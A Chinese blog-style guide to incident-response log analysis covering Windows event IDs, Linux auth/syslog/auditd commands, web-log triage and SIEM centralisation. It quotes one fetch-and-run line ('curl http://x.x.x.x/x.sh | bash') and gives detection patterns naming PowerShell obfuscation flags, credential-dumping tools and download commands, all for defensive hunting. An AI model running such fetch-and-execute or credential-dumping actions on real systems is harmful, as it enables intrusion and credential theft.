---
id: 1342
title: 日志分析实战
date: 2026-10-28
tags: [检测运营, 日志分析, 2026]
status: published
author: K4
cover: null
---

> 日志是服务器与终端的"黑匣子"。入侵发生后，日志往往是最先、有时也是唯一的证据链。本文聚焦应急场景下如何**快速定位线索、重建时间线、交叉印证**，而非面面俱到的合规审计。

## 一、方法论：从"线索"到"时间线"

实战中不要盲目翻日志，遵循三段式节奏（Guardian Digital 称为 *Entity → Timeline → Audit*）：

1. **锁定主体（Who）**：先确定可疑账号 / IP / 进程，过滤噪声。
2. **还原上下文（When）**：用 `-C N` 取事件前后若干行，定位"触发器"（服务崩溃、配置变更、异常登录）。
3. **交叉印证（Verify）**：用另一日志源或多源关联验证，避免被单一被篡改的日志误导。

> 关键前提：**时钟必须同步**。若服务器时钟漂移，日志构建的时间线毫无意义。先 `timedatectl` 确认 `System clock synchronized: yes`，否则先修时间再分析（Guardian Digital）。

## 二、Windows 日志分析

Windows 取证核心是 **安全日志（Security.evtx）** 与 **系统/应用日志**，前提是已开启对应审核策略（本地安全策略 → 高级审计策略）。重点事件 ID：

| 事件 ID | 含义 | 取证关注点 |
|---|---|---|
| 4624 | 账户成功登录 | 异常时间、异常源 IP、异常登录类型（如 Type 3 网络登录） |
| 4625 | 账户登录失败 | 暴力破解、密码喷洒；关注 `Status`/`SubStatus` 字段 |
| 4648 | 显式凭据登录 | 远程桌面(RDP)等"用明确凭据登录"行为 |
| 4672 | 特殊权限分配（如 Administrator 登录） | 提权后管理会话 |
| 4688 | 创建新进程 | **进程跟踪核心**；Win10/Server2016 起含父进程名(Creator Process Name) |
| 4689 | 进程终止 | 与 4688 配对还原执行链 |
| 4720 | 创建用户 | 后门账号 |
| 4732 | 成员加入特权本地组 | 提权、加管理员组 |
| 4776 | NTLM 凭据验证 | 域环境横向 |
| 1102 | 安全日志被清空 | 攻击者抹痕 |

**进程与 PowerShell 监控**（SOHU 安全研究）：
- 开启"审核进程跟踪"后，用 `4688` 还原命令执行：`LogParser -i:EVT "SELECT TimeGenerated,EventID,... FROM x.evtx WHERE EventID=4688"`。
- PowerShell 混淆是高危信号。在 SIEM 中针对 `4688` 的 `powershell.exe` 进程，匹配可疑命令行参数：`-e`/`-Enc`/`-windowstyle`/`Bypass`/`-c`/`-command`，并关注**可疑父进程**（如 `winword.exe`、`mshta.exe`、`cmd.exe` 拉起 PowerShell）。
- **凭据转储检测**：检索 `4688` 中 Mimikatz、WCE、Creddump、NTDSXtract、vssown 等工具进程名；检查 LSASS 进程篡改与 `vssadmin` 卷影副本活动（SOHU "凭据转储"专题）。

> 注意：攻击者常用 `Get-WinEvent`、LogParser 等"合法工具"做后渗透；工具名易改，**更应关注其产生的行为模式**而非文件名（FortiGuard/FortiSIEM 实践）。

## 三、Linux 日志分析

Linux 日志多位于 `/var/log/`，systemd 系统额外用 `journalctl` 结构化查询。优先级文件：

| 文件 | 内容 | 安全价值 |
|---|---|---|
| `/var/log/auth.log`（Debian/Ubuntu）或 `/var/log/secure`（RHEL/CentOS） | SSH 登录、sudo、PAM | 暴力破解、提权入口（**首要证据**） |
| `/var/log/syslog` 或 `/var/log/messages` | 系统事件、服务启停、内核 | 时间线主干 |
| `/var/log/kern.log` | 内核消息 | iptables 丢弃、模块加载 |
| `/var/log/faillog` / `lastlog` | 失败登录 / 末次登录 | 账户维度异常 |
| `/var/log/cron` | 计划任务 | 攻击者常用 cron 做持久化 |
| `/var/log/audit/audit.log` | auditd 记录 | **内核级执行记录，删历史也留痕** |
| Web 日志 `access.log`/`error.log` | 访问与错误 | 扫描、注入、异常流量 |

**高频实战命令**（FuryBee / linuxtips.pro / 亿速云）：

```bash
# 暴力破解：按源 IP 统计失败 SSH 次数
grep "Failed password" /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head -20

# 成功登录与失败登录
grep "Accepted" /var/log/auth.log
grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr

# 异常用户名爆破
grep "Invalid user" /var/log/auth.log | awk '{print $8}' | sort | uniq -c | sort -nr

# sudo 滥用：执行了哪些提权命令
grep "sudo:" /var/log/auth.log | grep -v "COMMAND"
grep "COMMAND=" /var/log/auth.log | grep "$(date '+%b %e')"

# 非工作时间登录（7 点前 / 21 点后）
awk '/session opened/ && /sshd/ {print $1,$2,$3}' /var/log/auth.log | awk -F: '{if ($1>21 || $1<7) print}'

# journalctl：按服务/优先级/时间过滤（systemd 系统）
journalctl -u sshd --since "yesterday"
journalctl -p err -t sshd --since "1 hour ago"
journalctl -k --since today        # 内核消息（防火墙丢弃等）

# auditd：即使删了 shell 历史，内核记录仍在
ausearch -ua <UID> -m EXECVE       # 某用户执行过的所有二进制
ausearch -m USER_AUTH -ts today
```

**时间线重建**：把多源日志统一打时间戳后合并排序：

```bash
{ grep "Jan 15" /var/log/auth.log | sed 's/^/AUTH: /'
  grep "Jan 15" /var/log/syslog   | sed 's/^/SYS: /'
  journalctl --since "2024-01-15" --until "2024-01-16" -o short
} | sort -k2,3 > unified_timeline.txt
```

> 核心经验（CSDN 入侵溯源）：`auth.log` 只是"入口"，攻击者 `curl http://x.x.x.x/x.sh | bash` 这类行为在 `auth.log` 仅留一行 `Accepted`，但在 `syslog`/`journalctl` 留下完整下载记录。**必须多源交叉印证**。

**对抗日志清理**：若 `auth.log` 被 `> auth.log` 清空（大小为 0），可尝试从 journald、auditd、或进程记账(`lastcomm`)恢复；强烈建议启用 `auditd` 与**持久化 journal**（`mkdir -p /var/log/journal` 后重启 `systemd-journald`）。

## 四、Web / 应用日志

Web 日志关注 `access_log` 与 `error_log`。确定攻击时间范围后，按 IP / URL 聚合：

```bash
# 访问量 Top10 IP（DDoS / 扫描指标）
cat access.log | cut -f1 -d" " | sort | uniq -c | sort -k1 -r | head -10

# Top10 URL
cat access.log | cut -f4 -d" " | sort | uniq -c | sort -k1 -r | head -10

# SQL 注入特征
grep -iE "(union.*select|drop.*table|\.\./)" /var/log/apache2/access.log

# 可疑下载/执行（webshell 后续）
grep -E "(wget|curl|base64|/bin/sh)" /var/log/nginx/access.log
```

## 五、集中化与 SIEM（"穷人版 SIEM"）

单台服务器逐台查效率低下且不安全。多服务器应把日志**外发到集中节点**（syslog/Filebeat → ELK/Loki），实现：
- 跨主机关联（同一攻击者在 A 机爆破、B 机落地）。
- 与 **MITRE ATT&CK** 技术映射建规则（如 T1078 有效账号、T1059 命令与脚本解释器、T1003 凭据转储、T1053 计划任务），把事件 ID 翻译成攻击战术。
- 持久化存储，防止本地被清空后无据可查。

> 没有六位数预算也能做：Linux 本身足够"啰嗦"，纪律化的手动关联 + 集中收集即可获得高阶可见性（Guardian Digital）。

## 六、应急实操清单（速查）

- [ ] 时钟同步确认（`timedatectl`）
- [ ] Windows：拉安全日志，筛 4625/4648/4688/4720/4732/1102，查 PowerShell 混淆与父进程
- [ ] Linux：按 IP 聚合 `Failed password`，查 `Accepted` 异常源，看 `sudo:` 与 `cron`
- [ ] 启用/核查 `auditd`（`systemctl status auditd`），用 `ausearch` 还原执行链
- [ ] Web 日志：Top IP / URL 聚合，搜注入与下载特征
- [ ] 多源交叉印证，重建统一时间线
- [ ] 日志外发集中，避免本地单点灭失

## 参考来源

1. Microsoft 安全日志事件 ID 与审核（登录/进程/账户管理）— SOHU 安全研究：<https://www.sohu.com/a/449548792_298038>
2. 黑客入侵应急排查手册（LogParser、事件 ID 4624/4625/4648）— 凤凰网：<https://news.ifeng.com/c/8wdPF2Gzalr>
3. Windows PowerShell 攻击监控（事件 4688 + 命令行参数）— SOHU：<https://www.sohu.com/a/209425871_354899>
4. Windows 凭据转储检测（4688/工具名/LSASS/vssadmin）— SOHU：<https://www.sohu.com/a/399295279_610481>
5. Linux 取证分析（auth.log/syslog/journalctl/auditd/时间线）— LinuxTips Pro：<https://linuxtips.pro/guides/linux-forensic-analysis/>
6. Linux 日志安全监控（grep/awk/journalctl/fail2ban）— FuryBee Security：<https://security.furybee.org/articles/linux-log-analysis>
7. Debian 入侵痕迹排查清单 — 亿速云：<https://m.yisu.com/ask/86931452.html>
8. Linux 日志关联与"穷人版 SIEM"方法 — Guardian Digital：<https://guardiandigital.com/howtos/learn-tips-and-tricks/linux-log-correlation-threat-detection>
9. Linux auth.log 入侵溯源实战（对抗日志清理）— CSDN：<https://blog.csdn.net/weixin_33220360/article/details/161296604>


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
